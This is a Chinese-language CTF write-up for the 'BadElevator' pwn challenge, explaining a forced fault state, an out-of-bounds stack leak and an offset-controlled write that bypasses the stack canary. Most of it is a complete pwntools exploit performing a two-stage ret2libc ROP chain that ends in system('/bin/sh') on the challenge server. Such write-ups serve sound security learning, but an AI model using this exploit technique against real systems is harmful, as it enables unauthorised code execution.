---
title: "BadElevator｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week1，BadElevator 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week1"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 3
challenge: "BadElevator"
discipline: "Pwn"
week: "Week1"
ShowToc: true
ShowPostNavLinks: true
---

双中心的电梯真的会坏吗？这题也是有点恶趣味，选项被XOR加密过了，但是IDA看函数名又解决了这个问题，问题不大还是看看保护再说，啧..一堆绿色，来者不善

![BadElevator 解题截图 1](9b43e16c9c82cfda73b0cc72ff912563.png)

我跳过中间审计大量菜单代码，以及被假后门逗笑了的过程，太难崩了后门函数是假的

![BadElevator 解题截图 2](196fbada8c59370fec2fd204b3261901.png)

（哈哈大笑）我不闹了，步入正题：菜单的call让我输入目标楼层。输入99这种超出范围(1~20)的数,程序会判定"严重故障",把状态设成 FAULT。这时再输maint就能进维护模式了。

但是最有用的是下图：

![BadElevator 解题截图 3](2badb09c5d305420fdda2222a28ee549.png)

read那一行，第40行。我们可以控制写到的地方，这里挺精妙的可以绕cancary，不过要将其完全利用，我们还需要另一个东西：

![BadElevator 解题截图 4](b8480f37982baa392fb902c36b235793.png)

如上图，这是我们可以控制泄露的东西，写了32却能读出来56，故意留的漏洞给我感动坏了。这是个还算好玩的ret2libc，让我对双中心的电梯产生的一定的阴影。先进维护模式，然后第一轮泄露libc，然后再回绕到main ，pwn掉这题。

exp:

```python
from pwn import *
context(arch = 'amd64' , os = 'Linux')
e = ELF('./chall')
libc = ELF('./libc.so.6')
io = remote('nc1.ctfplus.cn', 17366)

ret_site = 0x19d4

# 触发 HARD FAULT 解锁 maint,读第 0 条日志:read 32 却 write 56,越界带出栈内容
io.recvuntil(b'> ')
io.sendline(b'call')
io.recvuntil(b'floor> ')
io.sendline(b'99')
io.recvuntil(b'> ')
io.sendline(b'maint')
io.recvuntil(b'maint> ')
io.sendline(b'log')
io.recvuntil(b'log index> ')
io.sendline(b'0')
io.recvuntil(b'log entry: ')
leak = io.recv(56)

# 越界部分:leak[32:40]=enter_maint 的 rbp,leak[40:48]=call show_log 的返回地址
e.address = u64(leak[40:48]) - ret_site
ret = e.address + 0x101a
pop_rdi = e.sym['gadget_pop_rdi_ret']
rbp_em = u64(leak[32:40])
# rebuild_map 的 rbp = rbp_em-0x40;map = align16(rbp_rm-0x60);目标 = rbp_rm+8
rbp_rm = rbp_em - 0x40
map_addr = (rbp_rm - 0x60 + 15) & ~15
off = (rbp_rm + 8) - map_addr
chain_at = rbp_rm + 8
extra_ret = (chain_at % 16) // 8

# 第一轮 ROP:puts(got.puts) 泄 libc,再回 main 继续
io.sendline(b'rebuild')
io.recvuntil(b'floor count> ')
io.sendline(b'1')
io.recvuntil(b'write offset> ')
io.sendline(str(off).encode())
io.recvuntil(b'write length> ')
io.sendline(b'40')
io.recvuntil(b'map data> ')
io.send(flat([ret] * extra_ret, pop_rdi, e.got['puts'], e.plt['puts'], e.sym['main']))

libc.address = u64(io.recv(6).ljust(8, b'\x00')) - libc.sym['puts']

# 第二轮:重新触发 fault 进 maint,再越界读一次拿新的 rbp(ROP 回 main 后对齐变了)
io.recvuntil(b'> ')
io.sendline(b'call')
io.recvuntil(b'floor> ')
io.sendline(b'99')
io.recvuntil(b'> ')
io.sendline(b'maint')
io.recvuntil(b'maint> ')
io.sendline(b'log')
io.recvuntil(b'log index> ')
io.sendline(b'0')
io.recvuntil(b'log entry: ')
leak = io.recv(56)

rbp_em = u64(leak[32:40])
rbp_rm = rbp_em - 0x40
map_addr = (rbp_rm - 0x60 + 15) & ~15
off = (rbp_rm + 8) - map_addr
chain_at = rbp_rm + 8
extra_ret = (chain_at % 16) // 8

# 第二轮 ROP:system("/bin/sh")
payload = flat([ret] * extra_ret, pop_rdi, next(libc.search(b'/bin/sh\x00')), libc.sym['system'])
io.sendline(b'rebuild')
io.recvuntil(b'floor count> ')
io.sendline(b'1')
io.recvuntil(b'write offset> ')
io.sendline(str(off).encode())
io.recvuntil(b'write length> ')
io.sendline(str(len(payload)).encode())
io.recvuntil(b'map data> ')
io.send(payload)

io.interactive()

```

为啥这exp这么长？我设def就短点了，但我还是比较喜欢逻辑平铺的代码，费眼但可读性强（如果这样不好请私信告诉我，我可以更改exp风格）
